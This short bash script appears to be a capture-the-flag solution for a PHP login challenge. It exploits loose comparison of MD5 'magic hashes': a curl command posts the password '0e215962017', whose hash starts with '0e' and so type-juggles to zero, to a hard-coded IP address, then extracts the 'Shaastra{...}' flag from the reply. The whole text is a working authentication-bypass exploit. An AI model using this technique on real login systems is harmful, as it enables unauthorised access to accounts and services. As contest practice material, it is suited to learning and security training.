#!/usr/bin/env bash
# Php Login - MD5 magic hash. md5($pw) == "0e..." loose-compares to 0.
# 0e215962017 hashes to 0e... so it type-juggles to true.
curl -s -X POST http://34.14.161.157:8084/ \
  --data-urlencode 'password=0e215962017' | grep -i -o 'Shaastra{[^}]*}'
